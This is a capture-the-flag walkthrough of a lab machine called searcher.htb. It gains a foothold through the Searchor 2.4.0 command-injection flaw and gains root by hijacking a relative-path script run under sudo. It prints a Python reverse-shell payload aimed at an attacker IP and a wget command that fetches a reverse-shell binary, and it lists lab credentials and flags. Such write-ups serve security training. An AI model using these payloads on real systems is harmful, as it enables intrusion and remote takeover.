# Enumeration

| Property              | Value         |
| --------------------- | ------------- |
| IP                    | 10.10.11.208  |
| OS family             | Linux         |
| Ports                 | 22,80         |
| Domain                |               |
| Hostname              |               |
| Web server            | Apache/2.4.52 |
| Web server language   | Python/3.10.6 |
| Web server frameworks |               |

## Foothold
Initial enumeration
- Interesting ports: 22,80

HTTP
- Werkzeug/2.1.2 -> maybe public exploit
- Python/3.10.6
- Main page is a search engine aggregator
- Manually setting the engine results in an error
- Searchor 2.4.0 -> has CVE-2023-43364
	- Encode `', exec("import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('10.10.14.11',443));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(['/bin/sh','-i']);"))#` as the `engine` parameter
	- Public exploit `bash exploit.sh http://searcher.htb 10.10.14.11 443` (from git clone https://github.com/nikn0laty/Exploit-for-Searchor-2.4.0-Arbitrary-CMD-Injection.git) -> works

Commands
```bash
nmapy $ip
fb http://searcher.htb -x py,txt -d 2
gobuster vhost -u http://searcher.htb -w $SUBDOMS100k --append-domain searcher.htb -h  # Nothing
gobuster dns # slow, nothing until 2000

bash exploit.sh http://searcher.htb 10.10.14.11 443
```
## Privilege escalation

| Property       | Value                         |
| -------------- | ----------------------------- |
| Internal ports | 41045, 3000, 5000,, 222, 3306 |
| Processes      |                               |
| Architecture   |                               |
| Kernel version | 5.15.0-69-generic             |
| OS name        | Ubuntuy 22.04.2 LTS           |
| Mounts         |                               |
| Hostname       |                               |

Logged in as `svc`:
- Web home dir = /var/www/app
- Found cody creds in /var/www/app after finding .gitconfig in /home/svc
- Port 3000 - gitea
	- Can add http://gitea.searcher.htb/ to /etc/hosts as well for remote access
	- http://cody:jh1usoih2bkjaspwe92@gitea.searcher.htb/cody/Searcher_site.git is the remote
	- Gitea 1.18.0+rc1
- Port 5000 - main searcher.htb site
- Found `sudo -l` script: `sudo /usr/bin/python3 /opt/scripts/system-checkup.py *`
	- One of the options is `docker-inspect`, which probably uses `docker inspect` in the background, which support Go templates -> could try `{{ .ExecuteCmd "whoami" }}` 
		- `template parsing error: template: :1:3: executing "" at <.ExecuteCmd>: ExecuteCmd is not a method but has arguments` -> because `ExecuteCmd` was just an example but not an actual method
		- All JSON properties: `sudo /usr/bin/python3 /opt/scripts/system-checkup.py docker-inspect '{{ json . }}' 960873171e2e | jq` -> finds database password `yuiu1hoiu4i5ho1uh` for database user `gitea` for db name `gitea`
			- Password also works for `administrator` on the Gitea website -> can now check the contents of `full-checkup.sh`, which is a custom script


Commands
```bash
cat ~/.gitconfig  # Found username cody
cd /var/www/app; grep -R -i cody -l
cat .git/config  # cody:jh1usoih2bkjaspwe92

ssh svc@$ip  # With cody's password `jh1usoih2bkjaspwe92`
sudo -l  # sudo /usr/bin/python3 /opt/scripts/system-checkup.py

# Exploitation the sudo -l vuln
sudo /usr/bin/python3 /opt/scripts/system-checkup.py docker-ps
sudo /usr/bin/python3 /opt/scripts/system-checkup.py docker-inspect '{{ json . }}' 960873171e2e | jq  # Found the Go template from the `docker inspect` documentation
mysql -u gitea -p gitea  # Error about being unable to connect through socket
git clone http://administrator:yuiu1hoiu4i5ho1uh@gitea.searcher.htb/administrator/scripts.git
cat scripts/full-checkup.sh  # 

# system-checkup.py tries to run `./full-checkup.sh`, which is a relative path -> can override with our own exploit 
wget http://10.10.14.11/revy.elf -O ./full-checkup.sh; chmod +x ./full-checkup.sh
sudo /usr/bin/python3 /opt/scripts/system-checkup.py full-checkup
cat /root/root.txt
```
# Data
Users

| Username      | Password              | Hash | Email | Comments                       |
| ------------- | --------------------- | ---- | ----- | ------------------------------ |
| cody          | `jh1usoih2bkjaspwe92` |      |       | On Gitea                       |
| administrator | `yuiu1hoiu4i5ho1uh`   |      |       | On Gitea                       |
| svc           | `jh1usoih2bkjaspwe92` |      |       | On host                        |
| gitea         | `yuiu1hoiu4i5ho1uh`   |      |       | MySQL. DB name is also `gitea` |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | 2793ef1eb4779f003d84b1ab9295d15a |
| -------- | -------------------------------- |
| root.txt | 1fcb9e573efda9e87e176102873ba59b |
# Lessons learned
Misc
- Use found creds over SSH if you haven't tried that yet -> use them everywhere you can
- Check versions on web pages before trying out the functionality -> anything can be an existing framework/webapp, don't instantly assume it's custom-made
- If you see multiple ports open for web apps, do `cat /etc/hosts` to maybe find host names
